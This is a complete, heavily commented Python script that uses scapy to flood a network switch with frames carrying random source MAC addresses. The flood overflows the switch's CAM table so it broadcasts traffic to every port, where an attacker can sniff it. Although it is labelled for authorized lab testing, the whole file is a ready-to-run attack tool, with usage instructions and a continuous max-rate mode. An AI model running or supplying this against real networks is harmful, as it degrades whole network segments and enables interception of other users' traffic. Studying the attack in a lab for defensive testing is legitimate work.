#!/usr/bin/env python3
"""
MAC flooder (CAM-table overflow) for an isolated lab environment.

Sends a large volume of Ethernet frames, each with a randomly generated
source MAC address, out a chosen interface. A switch learns a MAC->port
mapping for every source it sees; flooding it with bogus sources fills the
finite CAM (MAC address) table. Once full, many switches "fail open" and
start flooding frames out every port (hub-like behaviour), which is what
lets an attacker on another port sniff traffic.

Intended for authorized testing only -- e.g. against a switch you own on an
isolated lab network. Running this against a switch you do not control is
disruptive (it degrades the whole segment) and is not authorized use.

Requirements:
    pip install scapy
    # Run as root on Linux. On Windows you also need Npcap.

Usage:
    sudo python3 mac_flood.py -i <iface> [-c <count>] [--delay <seconds>]

    -i / --iface   interface to flood out of (e.g. eth0)
    -c / --count   number of frames to send; 0 = run until Ctrl+C (default 0)
    --delay        optional seconds to sleep between frames (default 0 = max rate)

Example:
    sudo python3 mac_flood.py -i eth0
"""

# --- Imports ----------------------------------------------------------------
# argparse: parses the command-line flags (-i, -c, --delay) into an object.
# sys:      used here for a clean exit code on Ctrl+C.
import argparse
import sys

# Pull the specific scapy objects we need rather than "import *":
#   Ether  - builds a layer-2 Ethernet frame header (src/dst MAC).
#   IP     - builds a layer-3 IPv4 header (src/dst IP).
#   UDP    - builds a layer-4 UDP header (sport/dport).
#   RandMAC- a scapy "volatile" that yields a new random MAC each time it's used.
#   RandIP - same idea, but for a random IPv4 address.
#   sendp  - sends packets at layer 2 (raw frames, including the Ethernet header).
#   conf   - scapy's global config object (we use it to set the default iface).
from scapy.all import Ether, IP, UDP, RandMAC, RandIP, sendp, conf


# --- Frame construction -----------------------------------------------------
def build_frame():
    """
    Build and return ONE Ethernet frame with randomized addresses.

    Because RandMAC()/RandIP() are re-evaluated every time the frame is built,
    each call to this function produces a frame with brand-new addresses --
    which is exactly what overflows the switch's CAM table.
    """
    return (
        # Layer 2: random source MAC is the key field -- the switch records one
        # CAM entry per unique source MAC. Random dst MAC keeps frames distinct.
        Ether(src=RandMAC(), dst=RandMAC())
        # Layer 3: a throwaway IPv4 payload with random src/dst IPs. Not strictly
        # required for CAM flooding (which is layer 2), but it makes each frame a
        # well-formed, plausible-looking packet.
        / IP(src=RandIP(), dst=RandIP())
        # Layer 4: minimal UDP header so the frame carries a real payload.
        / UDP(sport=1234, dport=5678)
    )


# --- Entry point ------------------------------------------------------------
def main():
    # Set up the command-line argument parser and define each accepted flag.
    parser = argparse.ArgumentParser(description="MAC flooder for authorized lab testing.")
    # -i/--iface is required: scapy must know which NIC to blast frames out of.
    parser.add_argument("-i", "--iface", required=True, help="Interface to send on, e.g. eth0")
    # -c/--count: how many frames to send. 0 means "keep going until Ctrl+C".
    parser.add_argument("-c", "--count", type=int, default=0,
                        help="Frames to send (0 = until Ctrl+C, default)")
    # --delay: optional pause between frames. 0 sends as fast as possible.
    parser.add_argument("--delay", type=float, default=0.0,
                        help="Seconds between frames (default 0 = max rate)")
    # Read sys.argv and populate args.iface, args.count, args.delay.
    args = parser.parse_args()

    # Make the chosen interface scapy's default, so sendp() uses it.
    conf.iface = args.iface

    # Tell the operator what's happening and how to stop.
    print(f"[*] Flooding random source MACs out {args.iface} ...")
    print("[*] Press Ctrl+C to stop.")

    # Wrap the sending loop so Ctrl+C (KeyboardInterrupt) exits cleanly instead
    # of dumping a traceback.
    try:
        if args.count > 0:
            # FIXED-COUNT MODE -------------------------------------------------
            # Pre-build a list of `count` frames. Each build_frame() call
            # randomizes its own addresses, so the list is all-unique frames.
            frames = [build_frame() for _ in range(args.count)]
            # Send the whole batch in one call. `inter` spaces the frames out by
            # args.delay seconds (0 = back-to-back at max rate).
            sendp(frames, iface=args.iface, inter=args.delay, verbose=False)
            print(f"[+] Sent {args.count} frames.")
        else:
            # CONTINUOUS MODE --------------------------------------------------
            # Keep sending one fresh frame at a time until interrupted.
            sent = 0  # running total, for the progress counter
            while True:
                # Rebuild on every iteration so each frame has a NEW random MAC.
                # (Using scapy's loop=1 would just resend one identical frame,
                # which would NOT fill the CAM table.)
                sendp(build_frame(), iface=args.iface, inter=args.delay,
                      count=1, verbose=False)
                sent += 1
                # Print a progress update every 1000 frames (printing every
                # single frame would itself slow the flood down).
                if sent % 1000 == 0:
                    print(f"\r[+] Frames sent: {sent}", end="", flush=True)
    except KeyboardInterrupt:
        # Operator pressed Ctrl+C -- stop the flood and exit with status 0.
        print("\n[*] Stopped.")
        sys.exit(0)


# Standard Python idiom: only run main() when this file is executed directly,
# not when it's imported as a module.
if __name__ == "__main__":
    main()
